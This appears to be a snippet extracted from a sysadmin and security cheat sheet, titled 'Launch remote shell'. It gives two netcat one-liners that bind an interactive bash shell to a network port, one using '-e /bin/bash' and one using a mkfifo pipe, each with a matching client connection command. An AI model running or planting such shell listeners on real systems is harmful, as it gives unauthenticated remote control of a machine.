---
title: "Launch remote shell"
category: shell
language: bash
license: MIT
copyright: "Copyright (c) 2017 trimstray"
source: "https://github.com/trimstray/the-book-of-secret-knowledge/blob/7d37069a361d3fd9f214480755f7969744e866fa/README.md"
source_repo: "trimstray/the-book-of-secret-knowledge"
source_commit: 7d37069a361d3fd9f214480755f7969744e866fa
sha256: ac6d061f9691d761081c5f83490b5448fea43b365c5f55ed060170a97750f8c8
retrieved: 2026-12-11
---

# Launch remote shell

```bash
# 1)
server> nc -l 5000 -e /bin/bash
client> nc 10.240.30.3 5000

# 2)
server> rm -f /tmp/f; mkfifo /tmp/f
server> cat /tmp/f | /bin/bash -i 2>&1 | nc -l 127.0.0.1 5000 > /tmp/f
client> nc 10.240.30.3 5000
```

> Source: https://github.com/trimstray/the-book-of-secret-knowledge/blob/7d37069a361d3fd9f214480755f7969744e866fa/README.md
> License: MIT. Copyright (c) 2017 trimstray. Full text: THIRD_PARTY_LICENSES.md
